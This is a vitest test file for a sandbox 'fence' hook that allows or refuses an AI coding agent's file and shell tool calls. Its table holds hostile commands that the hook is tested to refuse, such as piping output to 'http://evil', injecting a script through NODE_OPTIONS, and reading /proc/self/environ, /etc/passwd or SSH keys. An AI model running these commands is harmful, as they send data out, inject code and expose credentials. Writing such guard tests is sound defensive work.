import { spawn } from "node:child_process";
import {
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterAll, afterEach, describe, expect, it } from "vitest";
import {
  decide,
  type FenceCall,
  type FenceRules,
  judge,
  readRules,
  record,
} from "../src/hands/hooks/fence.ts";
import { isMain } from "../src/main.ts";

// One fresh tree for the table: the judge only reads paths, so the rows share
// it. The process and record tests make their own state folder per test.

let root = "";
let app = "";
let writable = "";
let outside = "";
const roots: string[] = [];

function fresh(): void {
  root = mkdtempSync(join(tmpdir(), "fence-"));
  roots.push(root);
  app = join(root, "app");
  writable = join(root, "writable");
  outside = join(root, "outside");
  mkdirSync(app, { recursive: true });
  mkdirSync(writable, { recursive: true });
  mkdirSync(outside, { recursive: true });
  mkdirSync(join(app, "src"), { recursive: true });
  mkdirSync(join(app, "sub dir"), { recursive: true });
  writeFileSync(join(app, "x.ts"), "x");
  writeFileSync(join(app, "src", "x.ts"), "x");
  writeFileSync(join(app, "my file.txt"), "x");
  writeFileSync(join(app, "sub dir", "note.txt"), "x");
  writeFileSync(join(outside, "secret.txt"), "x");
  symlinkSync(outside, join(app, "link"), "dir");
}

// The table needs real folders, so the first tree exists before it is built.
fresh();

afterAll(() => {
  for (const made of roots) rmSync(made, { recursive: true, force: true });
});

const rules = (): FenceRules => ({ app, allowed: [app, writable] });

type Line = { tool: string; target: string; ok: boolean; reason: string; time: string };

function firstLine(lines: Line[], at: number): Line {
  const line = lines[at];
  if (line === undefined) throw new Error(`no log line ${at}`);
  return line;
}

// The helpers shape the calls the way the recorded payloads do.
const shellCall = (command: string): FenceCall => ({
  tool_name: "Bash",
  tool_input: { command, workdir: ".", sandbox_permissions: "use_default" },
  cwd: app,
});
const writeCall = (path: string): FenceCall => ({
  tool_name: "Write",
  tool_input: { file_path: path },
  cwd: app,
});
const readCall = (path: string): FenceCall => ({
  tool_name: "Read",
  tool_input: { file_path: path },
  cwd: app,
});
const editCall = (input: Record<string, unknown>): FenceCall => ({
  tool_name: "Edit",
  tool_input: input,
  cwd: app,
});

function table(): Array<{ name: string; call: FenceCall; want: string }> {
  return [
    // Edits and writes
    { name: "write inside the app", call: writeCall(join(app, "src", "x.ts")), want: "ok" },
    {
      name: "write outside every allowed folder",
      call: writeCall(join(outside, "x.ts")),
      want: "outside the allowed folders",
    },
    {
      name: "write that climbs out with ..",
      call: writeCall("../escape.ts"),
      want: "outside the allowed folders",
    },
    {
      name: "write through a symlink that leads outside",
      call: writeCall(join(app, "link", "new.txt")),
      want: "outside the allowed folders",
    },
    { name: "write into a second allowed folder", call: writeCall(join(writable, "out.txt")), want: "ok" },
    {
      name: "path with a space, nearest existing parent",
      call: writeCall(join(app, "sub dir", "new.txt")),
      want: "ok",
    },
    { name: "edit a file with a space", call: writeCall("my file.txt"), want: "ok" },
    { name: "write .env", call: writeCall(join(app, ".env")), want: "never" },
    { name: "write package.json", call: writeCall(join(app, "package.json")), want: "never" },
    { name: "write tsconfig.json", call: writeCall(join(app, "tsconfig.json")), want: "never" },
    { name: "write a snapshot", call: writeCall(join(app, "tests", "x.test.ts.snap")), want: "never" },
    {
      name: "write sonar-project.properties",
      call: writeCall(join(app, "sonar-project.properties")),
      want: "never",
    },
    { name: "edit a .pem file", call: writeCall(join(app, "server.pem")), want: "never" },
    { name: "edit an id_ key", call: writeCall(join(app, "id_ed25519")), want: "never" },
    {
      name: "write under .github",
      call: writeCall(join(app, ".github", "workflows", "ci.yml")),
      want: "never",
    },
    { name: "write under .git", call: writeCall(join(app, ".git", "config")), want: "never" },
    {
      name: "edit that moves a file inside",
      call: editCall({ file_path: "src/x.ts", operation: "move_from", new_file_path: "src/y.ts" }),
      want: "ok",
    },
    {
      name: "edit that moves to an outside path",
      call: editCall({ file_path: "src/x.ts", operation: "move_from", new_file_path: "../escape.ts" }),
      want: "outside the allowed folders",
    },
    {
      name: "edit that moves without a new path",
      call: editCall({ file_path: "src/x.ts", operation: "move_from" }),
      want: "could not be read",
    },
    {
      name: "edit that deletes a file",
      call: editCall({ file_path: "src/x.ts", operation: "delete" }),
      want: "ok",
    },
    {
      name: "edit with an unknown operation",
      call: editCall({ file_path: "src/x.ts", operation: "move_up" }),
      want: "not an operation the fence knows",
    },
    {
      name: "write that moves a file",
      call: { tool_name: "Write", tool_input: { file_path: "src/y.ts", operation: "move_to" }, cwd: app },
      want: "ok",
    },
    {
      name: "write with an unknown operation",
      call: { tool_name: "Write", tool_input: { file_path: "src/x.ts", operation: "delete_all" }, cwd: app },
      want: "not an operation the fence knows",
    },
    {
      name: "unknown tool with a path",
      call: { tool_name: "Foo", tool_input: { path: "src/x.ts" }, cwd: app },
      want: "not one of Tirion's tools",
    },
    {
      name: "unknown tool without a path",
      call: { tool_name: "Foo", tool_input: {}, cwd: app },
      want: "not one of Tirion's tools",
    },
    { name: "empty file path", call: writeCall(""), want: "could not be read" },
    {
      name: "closing an error record is allowed",
      call: { tool_name: "resolve_edit_failure", tool_input: {}, cwd: app },
      want: "ok",
    },
    {
      name: "reading a tool description is allowed",
      call: { tool_name: "load_tool_schema", tool_input: { name: "apply_patch" }, cwd: app },
      want: "ok",
    },
    {
      name: "reading what changed is allowed",
      call: { tool_name: "diff_context", tool_input: { paths: ["src"] }, cwd: app },
      want: "ok",
    },
    {
      name: "glob inside the app",
      call: { tool_name: "glob", tool_input: { path: "src" }, cwd: app },
      want: "ok",
    },
    {
      name: "grep outside the app",
      call: { tool_name: "grep", tool_input: { path: outside }, cwd: app },
      want: "outside the app folder",
    },
    {
      name: "glob with an absolute pattern",
      call: { tool_name: "glob", tool_input: { pattern: "/etc/*" }, cwd: app },
      want: "must stay inside",
    },
    {
      name: "glob with .. in the pattern",
      call: { tool_name: "glob", tool_input: { pattern: "../**" }, cwd: app },
      want: "must stay inside",
    },
    {
      name: "glob with .. inside braces",
      call: { tool_name: "glob", tool_input: { pattern: "{..,src}/**" }, cwd: app },
      want: "must stay inside",
    },
    {
      name: "glob with .. as a last part",
      call: { tool_name: "glob", tool_input: { pattern: "src/.." }, cwd: app },
      want: "must stay inside",
    },
    {
      name: "glob with dots that are not a whole part",
      call: { tool_name: "glob", tool_input: { pattern: "src/a..b/*.ts" }, cwd: app },
      want: "ok",
    },
    {
      name: "glob with a relative pattern",
      call: { tool_name: "glob", tool_input: { pattern: "src/**/*.ts" }, cwd: app },
      want: "ok",
    },
    {
      name: "grep tool with .. in the pattern",
      call: { tool_name: "grep", tool_input: { pattern: "a/../b" }, cwd: app },
      want: "must stay inside",
    },
    // Reads
    { name: "read inside the app", call: readCall("src/x.ts"), want: "ok" },
    {
      name: "read outside the app",
      call: readCall(join(outside, "secret.txt")),
      want: "outside the app folder",
    },
    {
      name: "read the second allowed folder",
      call: readCall(join(writable, "out.txt")),
      want: "outside the app folder",
    },
    { name: "read .env", call: readCall(join(app, ".env")), want: "never" },
    { name: "read a key in the home folder", call: readCall("~/.ssh/id_rsa"), want: "never" },
    { name: "read a file with a space", call: readCall("my file.txt"), want: "ok" },
    { name: "read package.json", call: readCall("package.json"), want: "ok" },
    { name: "read tsconfig.json", call: readCall("tsconfig.json"), want: "ok" },
    { name: "read the lock file", call: readCall("package-lock.json"), want: "ok" },
    { name: "read the vitest config", call: readCall("vitest.config.ts"), want: "ok" },
    {
      name: "read a snapshot stays closed",
      call: readCall(join(app, "tests", "x.test.ts.snap")),
      want: "never",
    },
    // Shell: git and the network
    { name: "git status", call: shellCall("git status"), want: "ok" },
    { name: "git diff of one file", call: shellCall("git diff src/x.ts"), want: "ok" },
    { name: "git show with stat", call: shellCall("git show --stat"), want: "ok" },
    { name: "git log oneline", call: shellCall("git log --oneline"), want: "ok" },
    { name: "git log oneline with a count", call: shellCall("git log --oneline -5"), want: "ok" },
    { name: "git show a rev path inside", call: shellCall("git show HEAD:src/x.ts"), want: "ok" },
    { name: "git diff with context lines", call: shellCall("git diff -U2 src/x.ts"), want: "ok" },
    { name: "git push", call: shellCall("git push origin main"), want: "read-only git" },
    { name: "git commit", call: shellCall("git commit -m x"), want: "read-only git" },
    { name: "git -C /x push", call: shellCall("git -C /x push"), want: "before the git subcommand" },
    { name: "git -C outside status", call: shellCall("git -C /x status"), want: "before the git subcommand" },
    {
      name: "git --exec-path=/tmp status",
      call: shellCall("git --exec-path=/tmp status"),
      want: "before the git subcommand",
    },
    {
      name: "git diff --output=/tmp/x",
      call: shellCall("git diff --output=/tmp/x"),
      want: "not an allowed option for git",
    },
    {
      name: "git log --output=package.json",
      call: shellCall("git log --output=package.json"),
      want: "not an allowed option for git",
    },
    {
      name: "git show --ext-diff",
      call: shellCall("git show --ext-diff"),
      want: "not an allowed option for git",
    },
    { name: "git show HEAD:.env", call: shellCall("git show HEAD:.env"), want: "never" },
    { name: "GIT_DIR=x git commit", call: shellCall("GIT_DIR=x git commit"), want: "sets the environment" },
    { name: "/usr/bin/git push", call: shellCall("/usr/bin/git push"), want: "outside the app folder" },
    { name: "gh", call: shellCall("gh pr view"), want: "network" },
    { name: "curl", call: shellCall("curl https://example.com"), want: "network" },
    { name: "wget", call: shellCall("wget http://example.com/x"), want: "network" },
    { name: "ssh", call: shellCall("ssh host"), want: "network" },
    {
      name: "bash with a raised sandbox permission",
      call: {
        tool_name: "Bash",
        tool_input: { command: "ls", sandbox_permissions: "with_network" },
        cwd: app,
      },
      want: "sandbox permission",
    },
    {
      name: "bash with a workdir outside the app",
      call: { tool_name: "Bash", tool_input: { command: "ls", workdir: ".." }, cwd: app },
      want: "outside the app folder",
    },
    {
      name: "bash without a command",
      call: { tool_name: "Bash", tool_input: { workdir: "." }, cwd: app },
      want: "could not be read",
    },
    {
      name: "bash counts relative paths from its workdir",
      call: { tool_name: "Bash", tool_input: { command: "cat x.ts", workdir: "src" }, cwd: app },
      want: "ok",
    },
    {
      name: "bash cannot leave the app from its workdir",
      call: { tool_name: "Bash", tool_input: { command: "cat ../../secret.txt", workdir: "src" }, cwd: app },
      want: "outside the app folder",
    },
    // Shell: rm, packages, npx
    {
      name: "rm -r outside the allowed folders",
      call: shellCall("rm -r ../outside"),
      want: "outside the allowed folders",
    },
    { name: "rm -r inside the app", call: shellCall("rm -r build"), want: "ok" },
    { name: "rm one file", call: shellCall("rm file.txt"), want: "ok" },
    { name: "rm package.json", call: shellCall("rm package.json"), want: "never" },
    { name: "npm install", call: shellCall("npm install left-pad"), want: "packages may not be added" },
    { name: "yarn add", call: shellCall("yarn add left-pad"), want: "packages may not be added" },
    { name: "pnpm publish", call: shellCall("pnpm publish"), want: "packages may not be added" },
    { name: "npm test", call: shellCall("npm test"), want: "ok" },
    { name: "npm run typecheck", call: shellCall("npm run typecheck"), want: "ok" },
    { name: "yarn lint", call: shellCall("yarn lint"), want: "ok" },
    { name: "yarn workspace test", call: shellCall("yarn workspace api test"), want: "ok" },
    { name: "yarn workspace run test", call: shellCall("yarn workspace api run test"), want: "ok" },
    {
      name: "npm run an unknown script",
      call: shellCall("npm run mystery"),
      want: "Only the scripts test, lint and typecheck",
    },
    {
      name: "npm test with --config",
      call: shellCall("npm test -- --config=/tmp/x"),
      want: "not an allowed option for test commands",
    },
    {
      name: "npm test with --config as a separate word",
      call: shellCall("npm test -- --config /tmp/x"),
      want: "not an allowed option for test commands",
    },
    {
      name: "npm test with a reporter file",
      call: shellCall("npm test -- --reporter=/tmp/x.js"),
      want: "may not point a test command",
    },
    {
      name: "NODE_OPTIONS before npm test",
      call: shellCall("NODE_OPTIONS=--require=./evil.js npm test"),
      want: "sets the environment",
    },
    { name: "PATH before npm test", call: shellCall("PATH=src npm test"), want: "sets the environment" },
    { name: "npx vitest", call: shellCall("npx vitest run"), want: "ok" },
    { name: "npx tsc", call: shellCall("npx tsc --noEmit"), want: "ok" },
    { name: "npx something not installed", call: shellCall("npx cowsay hi"), want: "npx is only allowed" },
    {
      name: "npx eslint --fix outside",
      call: shellCall("npx eslint --fix ../outside.ts"),
      want: "outside the allowed folders",
    },
    { name: "npx eslint --fix inside", call: shellCall("npx eslint --fix src/x.ts"), want: "ok" },
    {
      name: "npx vitest with -c and a path",
      call: shellCall("npx vitest -c/tmp/x"),
      want: "not an allowed option for test commands",
    },
    {
      name: "npx option before the program",
      call: shellCall("npx --package=evil tsc"),
      want: "before the program name",
    },
    {
      name: "npx tsc with --outDir",
      call: shellCall("npx tsc --outDir /tmp"),
      want: "not an allowed option for test commands",
    },
    {
      name: "npx tsc with -p",
      call: shellCall("npx tsc -p /tmp"),
      want: "not an allowed option for test commands",
    },
    {
      name: "npx vitest with allowed options",
      call: shellCall("npx vitest --bail=1 --reporter=json"),
      want: "ok",
    },
    { name: "npm test with coverage off", call: shellCall("npm test -- --coverage=false"), want: "ok" },
    // Shell: redirects and hidden execution
    {
      name: "redirect outside the allowed folders",
      call: shellCall("cat src/x.ts > ../../out.txt"),
      want: "Redirects are only allowed",
    },
    { name: "redirect inside the app", call: shellCall("cat src/x.ts > out.txt"), want: "ok" },
    { name: "redirect to /dev/null", call: shellCall("cat src/x.ts > /dev/null"), want: "ok" },
    { name: "stderr redirect with a file descriptor", call: shellCall("npm test 2> out.txt"), want: "ok" },
    { name: "stderr onto stdout", call: shellCall("npm test 2>&1"), want: "ok" },
    {
      name: "read from a redirected input outside",
      call: shellCall("cat < ../../secret.txt"),
      want: "outside the app folder",
    },
    { name: "node -e", call: shellCall('node -e "console.log(1)"'), want: "not an allowed command" },
    { name: "bash -c", call: shellCall('bash -c "git push"'), want: "not an allowed command" },
    { name: "eval", call: shellCall('eval "git push"'), want: "hides what runs" },
    { name: "base64", call: shellCall("base64 -d /tmp/secret"), want: "hides what runs" },
    { name: "command substitution", call: shellCall("echo $(pwd)"), want: "Variables" },
    { name: "backticks", call: shellCall("echo `date`"), want: "Variables" },
    { name: "process substitution", call: shellCall("cat <(git push)"), want: "Variables" },
    { name: "brace expansion", call: shellCall("cat {/etc/passwd,x}"), want: "Brace expansion" },
    { name: "echo with plain words", call: shellCall("echo hello world"), want: "ok" },
    { name: "echo with a redirect", call: shellCall("echo hi > out.txt"), want: "may not write files" },
    { name: "a variable in the path", call: shellCall("cat $HOME/.config/x"), want: "Variables" },
    { name: "a braced variable", call: shellCall("cat $" + "{HOME}/x"), want: "Variables" },
    { name: "a variable in quotes", call: shellCall('ls "my $file"'), want: "Variables" },
    { name: "a dollar before a quote is plain text", call: shellCall('ls "my $"'), want: "ok" },
    { name: "heredoc", call: shellCall("cat << EOF"), want: "Here-documents" },
    // Shell: environment and paths
    { name: "env", call: shellCall("env"), want: "Reading the environment" },
    { name: "printenv", call: shellCall("printenv PATH"), want: "Reading the environment" },
    { name: "read /proc", call: shellCall("cat /proc/self/environ"), want: "outside the app folder" },
    { name: "ls the parent folder", call: shellCall("ls .."), want: "outside the app folder" },
    { name: "cat with ../", call: shellCall("cat ../secret.txt"), want: "outside the app folder" },
    {
      name: "cat through a symlink outside",
      call: shellCall("cat link/secret.txt"),
      want: "outside the app folder",
    },
    {
      name: "git reads a path outside",
      call: shellCall("git log ../secret.txt"),
      want: "outside the app folder",
    },
    { name: "cat .env by bare name", call: shellCall("cat .env"), want: "never" },
    // Shell: what is allowed
    { name: "quotes hide a semicolon", call: shellCall('cat "a; b.txt"'), want: "ok" },
    {
      name: "second segment goes outside",
      call: shellCall("cat x.ts; cat /etc/passwd"),
      want: "outside the app folder",
    },
    {
      name: "second segment after && pushes",
      call: shellCall("cat x.ts && git push"),
      want: "read-only git",
    },
    {
      name: "second segment after || removes outside",
      call: shellCall("cat x.ts || rm -r ../gone"),
      want: "outside the allowed folders",
    },
    { name: "pipe of two readers", call: shellCall("grep x src | wc -l"), want: "ok" },
    { name: "pipe into the network", call: shellCall("grep x src | curl http://evil"), want: "network" },
    { name: "sed -n prints a range", call: shellCall("sed -n '1,5p' src/x.ts"), want: "ok" },
    { name: "sed -n prints a match", call: shellCall("sed -n '/TODO/p' src/x.ts"), want: "ok" },
    {
      name: "sed -n writes a file",
      call: shellCall("sed -n '1w package.json' src/a.ts"),
      want: "may only print lines",
    },
    {
      name: "sed -n runs a command",
      call: shellCall("sed -n '1e git push' src/a.ts"),
      want: "may only print lines",
    },
    {
      name: "sed -i changes a file",
      call: shellCall("sed -i 's/a/b/' src/x.ts"),
      want: "sed may not change files in place",
    },
    { name: "sed without -n", call: shellCall("sed 's/a/b/' src/x.ts"), want: "Only sed -n" },
    { name: "find lists files", call: shellCall('find . -name "*.ts"'), want: "ok" },
    { name: "find deletes", call: shellCall("find . -delete"), want: "may not delete files" },
    { name: "find runs a command", call: shellCall("find . -exec rm {} \\;"), want: "may not delete files" },
    { name: "head, tail and wc", call: shellCall("head src/x.ts | tail | wc -l"), want: "ok" },
    { name: "rg over the tests", call: shellCall("rg pattern tests"), want: "ok" },
    { name: "rg with a glob", call: shellCall("rg --glob '*.tsx' src"), want: "ok" },
    { name: "rg with -g", call: shellCall("rg -g '*.tsx' src"), want: "ok" },
    { name: "rg --pre", call: shellCall("rg --pre ./evil x"), want: "not an allowed option for rg" },
    { name: "ls with joined flags", call: shellCall("ls -la"), want: "ok" },
    { name: "grep with after-context", call: shellCall("grep -A2 pattern src/x.ts"), want: "ok" },
    { name: "two lines, both allowed", call: shellCall("cat src/x.ts\ncat src/x.ts"), want: "ok" },
  ];
}

describe("the fence judge", () => {
  it.each(table())("$name", ({ call, want }) => {
    const verdict = judge(call, rules());
    if (want === "ok") {
      expect(verdict).toEqual({ ok: true });
      return;
    }
    expect(verdict.ok).toBe(false);
    if (!verdict.ok) expect(verdict.reason).toContain(want);
  });

  it("lets an empty command through", () => {
    expect(judge({ tool_name: "Bash", tool_input: { command: "  " }, cwd: app }, rules())).toEqual({
      ok: true,
    });
  });
});

describe("a cd that goes nowhere, and read_slice by its own name", () => {
  const says = (tool: string, input: Record<string, unknown>): boolean =>
    judge({ tool_name: tool, tool_input: input, cwd: app }, rules()).ok;
  const bash = (command: string, workdir = "."): boolean => says("Bash", { command, workdir });

  it("lets a cd to the folder it is already in pass, and judges what follows as before", () => {
    expect(bash(`cd ${app} && ls`)).toBe(true);
    expect(bash("cd . && ls")).toBe(true);
    expect(bash(`cd ${app} && cat ../secret.txt`)).toBe(false);
    expect(bash(`cd ${app} && curl http://127.0.0.1`)).toBe(false);
  });

  it("still refuses every cd that would move", () => {
    for (const to of ["..", "/", "~", "-", "src", "$HOME", `${app}/..`, `${app} /`]) {
      expect(bash(`cd ${to} && ls`), to).toBe(false);
    }
    expect(bash("cd && ls")).toBe(false);
    expect(bash(`${app}/cd . && ls`)).toBe(false);
    expect(bash(`cd ${app} > ../out.txt`)).toBe(false);
  });

  it("reads one named file inside the app, and no list of files", () => {
    expect(says("read_slice", { path: "package.json", requests: null })).toBe(true);
    expect(says("read_slice", { path: "../secret.txt", requests: null })).toBe(false);
    expect(says("read_slice", { path: ".env" })).toBe(false);
    expect(says("read_slice", { path: "package.json", requests: [{ path: "/etc/passwd" }] })).toBe(false);
    expect(says("read_slice", {})).toBe(false);
  });
});

describe("the fence bookkeeping", () => {
  afterEach(() => {
    for (const made of roots) rmSync(made, { recursive: true, force: true });
  });

  it("records one line per decision, with the target cut to 200 characters", () => {
    fresh();
    const state = mkdtempSync(join(tmpdir(), "fence-state-"));
    record(state, shellCall(`cat ${"a".repeat(300)}.ts`), { ok: true }, app);
    record(
      state,
      writeCall(join(outside, "x.ts")),
      { ok: false, reason: "outside the allowed folders" },
      app,
    );
    record(state, writeCall(join(app, "src", "x.ts")), { ok: true }, app);
    record(
      state,
      editCall({
        file_path: join(app, "src", "a.txt"),
        operation: "move_from",
        new_file_path: join(app, "src", "b.txt"),
      }),
      { ok: true },
      app,
    );
    record(state, { tool_name: "glob", tool_input: { pattern: "src/**/*.ts" }, cwd: app }, { ok: true }, app);
    const lines = readFileSync(join(state, "fence.jsonl"), "utf8")
      .trim()
      .split("\n")
      .map((line) => JSON.parse(line));
    expect(lines).toHaveLength(5);
    const one = firstLine(lines, 0);
    const two = firstLine(lines, 1);
    expect(one.tool).toBe("Bash");
    expect(one.target).toHaveLength(200);
    expect(one.ok).toBe(true);
    expect(two.ok).toBe(false);
    expect(two.reason).toContain("outside the allowed folders");
    expect(two.target).toBe(join(outside, "x.ts"));
    const inside = firstLine(lines, 2);
    expect(inside.target).toBe(join("src", "x.ts"));
    const move = firstLine(lines, 3);
    expect(move.tool).toBe("Edit");
    expect(move.target).toBe(`${join("src", "a.txt")} -> ${join("src", "b.txt")}`);
    expect(firstLine(lines, 4).target).toBe("src/**/*.ts");
    expect(typeof one.time).toBe("string");
    rmSync(state, { recursive: true, force: true });
  });

  it("does not call this test file the main module", () => {
    expect(isMain("file:///definitely/not/this/file.ts")).toBe(false);
  });

  it("refuses when the judge itself throws", () => {
    const bad = {
      tool_name: "shell",
      get tool_input(): Record<string, unknown> {
        throw new Error("boom");
      },
      cwd: app,
    } as unknown as FenceCall;
    expect(decide(bad, null).ok).toBe(false);
    expect(decide(null, null).ok).toBe(false);
  });

  it("reads only app and allowed from turn.json, and nothing when it is missing", () => {
    fresh();
    const state = mkdtempSync(join(tmpdir(), "fence-state-"));
    writeFileSync(
      join(state, "turn.json"),
      JSON.stringify({
        app,
        card: { id: "a-b-c" },
        url: "http://bench",
        allowed: [app, writable],
        refusals: 0,
      }),
    );
    expect(readRules(state)).toEqual({ app, allowed: [app, writable] });
    expect(readRules(join(state, "nope"))).toEqual({ app: "", allowed: [] });
    rmSync(state, { recursive: true, force: true });
  });
});

describe("an app that says how one test file is run", () => {
  const one = "yarn workspace web test <file>";
  const app1 = (): FenceRules => ({ ...rules(), oneTest: one });
  it.each([
    "yarn test",
    "yarn test -- --run src/x.test.ts",
    "yarn run test",
    "npm test",
    "yarn workspace web test",
  ])("refuses the whole suite, %s, and says what to run", (command) => {
    const verdict = judge(shellCall(command), app1());
    expect(verdict.ok).toBe(false);
    expect(verdict).toMatchObject({ reason: expect.stringContaining(one) });
  });
  it.each([
    "yarn workspace web test src/x.test.ts",
    "yarn workspace web run test --run src/x.test.ts",
    "yarn typecheck",
  ])("lets %s run", (command) => {
    expect(judge(shellCall(command), app1())).toEqual({ ok: true });
  });
});

describe("an app folder that is reached through a link", () => {
  it.each([
    ["by the link's name", (door: string) => door],
    ["by its real name", () => realpathSync(app)],
  ])("opens the app's files %s, and still nothing outside", (_what, as) => {
    fresh();
    const state = mkdtempSync(join(tmpdir(), "fence-door-"));
    const door = join(root, "door");
    symlinkSync(app, door, "dir");
    writeFileSync(join(state, "turn.json"), JSON.stringify({ app: door, allowed: ["src/"] }));
    const through = readRules(state);
    const at = as(door);
    const inApp = (call: FenceCall): FenceCall => ({ ...call, cwd: at });
    expect(judge(inApp(readCall(join(at, "x.ts"))), through)).toEqual({ ok: true });
    expect(judge(inApp(writeCall(join(at, "src", "x.ts"))), through)).toEqual({ ok: true });
    expect(judge(inApp(writeCall(join(at, "x.ts"))), through).ok).toBe(false);
    expect(judge(inApp(readCall(join(at, "link", "secret.txt"))), through).ok).toBe(false);
    expect(judge(inApp(readCall(join(outside, "secret.txt"))), through).ok).toBe(false);
    rmSync(state, { recursive: true, force: true });
  });
});

describe("the fence hook as a process", () => {
  const hook = fileURLToPath(new URL("../src/hands/hooks/fence.ts", import.meta.url));

  const hooks = fileURLToPath(new URL("../src/hands/hooks", import.meta.url));
  const mainFile = fileURLToPath(new URL("../src/main.ts", import.meta.url));

  function run(here: string, state: string, input: string): Promise<{ code: number | null; stderr: string }> {
    return new Promise((resolve) => {
      const child = spawn(process.execPath, [here], { env: { ...process.env, NOCTULE_STATE: state } });
      let stderr = "";
      child.stderr.on("data", (chunk) => {
        stderr += chunk;
      });
      child.on("exit", (code) => resolve({ code, stderr }));
      child.on("error", () => resolve({ code: -1, stderr }));
      child.stdin.end(input);
    });
  }

  function setState(): string {
    fresh();
    const state = mkdtempSync(join(tmpdir(), "fence-hook-"));
    writeFileSync(
      join(state, "turn.json"),
      JSON.stringify({ app, card: {}, url: "http://bench", allowed: [app, writable], refusals: 0 }),
    );
    return state;
  }

  // A state folder with no turn.json in it.
  function bareState(): string {
    return mkdtempSync(join(tmpdir(), "fence-hook-"));
  }

  // The hook copied to a home of its own, so its own path can hold a space
  // or be reached through a link without touching the repository. The copy
  // keeps the repository's shape: src/main.ts, all of src/hands/hooks and a
  // package.json that makes the folder ESM.
  function copiedHook(home: string): string {
    mkdirSync(join(home, "src", "hands", "hooks"), { recursive: true });
    for (const name of readdirSync(hooks)) {
      writeFileSync(join(home, "src", "hands", "hooks", name), readFileSync(join(hooks, name)));
    }
    writeFileSync(join(home, "src", "main.ts"), readFileSync(mainFile));
    writeFileSync(join(home, "package.json"), '{"type":"module"}');
    return join(home, "src", "hands", "hooks", "fence.ts");
  }

  function logged(state: string): Line[] {
    return readFileSync(join(state, "fence.jsonl"), "utf8")
      .trim()
      .split("\n")
      .map((line) => JSON.parse(line));
  }

  afterEach(() => {
    for (const made of roots) rmSync(made, { recursive: true, force: true });
  });

  it("lets a good call through and logs it", async () => {
    const state = setState();
    const result = await run(hook, state, JSON.stringify(writeCall(join(app, "ok.txt"))));
    expect(result.code).toBe(0);
    expect(firstLine(logged(state), 0).ok).toBe(true);
    rmSync(state, { recursive: true, force: true });
  });

  it("refuses a bad call with the reason on stderr and in the log", async () => {
    const state = setState();
    const result = await run(hook, state, JSON.stringify(writeCall(join(outside, "x.ts"))));
    expect(result.code).toBe(2);
    expect(result.stderr).toContain("outside the allowed folders");
    const line = firstLine(logged(state), 0);
    expect(line.ok).toBe(false);
    expect(line.reason).toContain("outside the allowed folders");
    rmSync(state, { recursive: true, force: true });
  });

  it("refuses input it cannot read", async () => {
    const state = setState();
    const result = await run(hook, state, "not json");
    expect(result.code).toBe(2);
    expect(firstLine(logged(state), 0).ok).toBe(false);
    rmSync(state, { recursive: true, force: true });
  });

  it("refuses an empty stdin", async () => {
    const state = setState();
    const result = await run(hook, state, "");
    expect(result.code).toBe(2);
    rmSync(state, { recursive: true, force: true });
  });

  it("refuses when turn.json is missing", async () => {
    const state = bareState();
    const result = await run(hook, state, JSON.stringify(writeCall(join(outside, "x.ts"))));
    expect(result.code).toBe(2);
    rmSync(state, { recursive: true, force: true });
  });

  it("starts from a folder with a space in its name and refuses", async () => {
    const home = mkdtempSync(join(tmpdir(), "fence hook with space-"));
    const state = setState();
    const result = await run(copiedHook(home), state, JSON.stringify(writeCall(join(outside, "x.ts"))));
    expect(result.code).toBe(2);
    expect(result.stderr).toContain("outside the allowed folders");
    rmSync(state, { recursive: true, force: true });
  });

  it("starts through a symlink and refuses", async () => {
    const home = mkdtempSync(join(tmpdir(), "fence-link-"));
    mkdirSync(join(home, "link"), { recursive: true });
    symlinkSync(hook, join(home, "link", "fence.ts"));
    const state = setState();
    const result = await run(
      join(home, "link", "fence.ts"),
      state,
      JSON.stringify(writeCall(join(outside, "x.ts"))),
    );
    expect(result.code).toBe(2);
    expect(result.stderr).toContain("outside the allowed folders");
    rmSync(state, { recursive: true, force: true });
  });
});

describe("the recorded payloads of the real Tirion", () => {
  const payloads = fileURLToPath(new URL("fixtures/tirion-hook-payloads.jsonl", import.meta.url));
  const fixtureRules = (): FenceRules => ({ app, allowed: [join(app, "src", "**")] });

  type Payload = { tool_name: string; tool_input: Record<string, unknown>; cwd: string };

  // "/app" in the fixture stands for the app folder of the test.
  function remap(row: Payload): FenceCall {
    const swap = (value: string): string =>
      value === "/app" ? app : value.startsWith("/app/") ? join(app, value.slice(5)) : value;
    const input: Record<string, unknown> = {};
    for (const [key, value] of Object.entries(row.tool_input)) {
      input[key] = typeof value === "string" ? swap(value) : value;
    }
    return { tool_name: row.tool_name, tool_input: input, cwd: swap(row.cwd) };
  }

  function rows(): Payload[] {
    return readFileSync(payloads, "utf8")
      .trim()
      .split("\n")
      .map((line) => JSON.parse(line) as Payload);
  }

  it("allows every recorded call as it was made", () => {
    fresh();
    for (const row of rows()) {
      expect(judge(remap(row), fixtureRules())).toEqual({ ok: true });
    }
  });

  it("refuses the same calls with a bad path", () => {
    fresh();
    const gate = { app, allowed: [join(app, "src", "*")] };
    const bad = [join(app, "package.json"), join(app, ".git", "config"), "../x"];
    for (const row of rows()) {
      const call = remap(row);
      // A reader may read the tool settings, so only a path that leaves the
      // app is a refusal for it; writes and commands refuse all three.
      const targets =
        call.tool_name === "Read" || call.tool_name === "glob" || call.tool_name === "grep" ? ["../x"] : bad;
      for (const target of targets) {
        if (call.tool_name === "Write" || call.tool_name === "Edit") {
          const input: Record<string, unknown> = { ...call.tool_input, file_path: target };
          if (typeof call.tool_input.new_file_path === "string") input.new_file_path = target;
          expect(judge({ ...call, tool_input: input }, gate).ok).toBe(false);
        } else if (call.tool_name === "Bash") {
          const input = { ...call.tool_input, command: `rm ${target}` };
          expect(judge({ ...call, tool_input: input }, gate).ok).toBe(false);
        } else if (call.tool_name === "Read" || call.tool_name === "glob" || call.tool_name === "grep") {
          const key = "file_path" in call.tool_input ? "file_path" : "path";
          expect(judge({ ...call, tool_input: { ...call.tool_input, [key]: target } }, gate).ok).toBe(false);
        }
      }
    }
    // A delete of a test file is refused, as rm is: tests/ is outside the
    // allowed folders of a real night.
    const deleting = rows().find((row) => row.tool_input.operation === "delete");
    if (deleting !== undefined) {
      const call = remap(deleting);
      const input = { ...call.tool_input, file_path: join(app, "tests", "a.test.ts") };
      expect(judge({ ...call, tool_input: input }, fixtureRules()).ok).toBe(false);
    }
  });
});
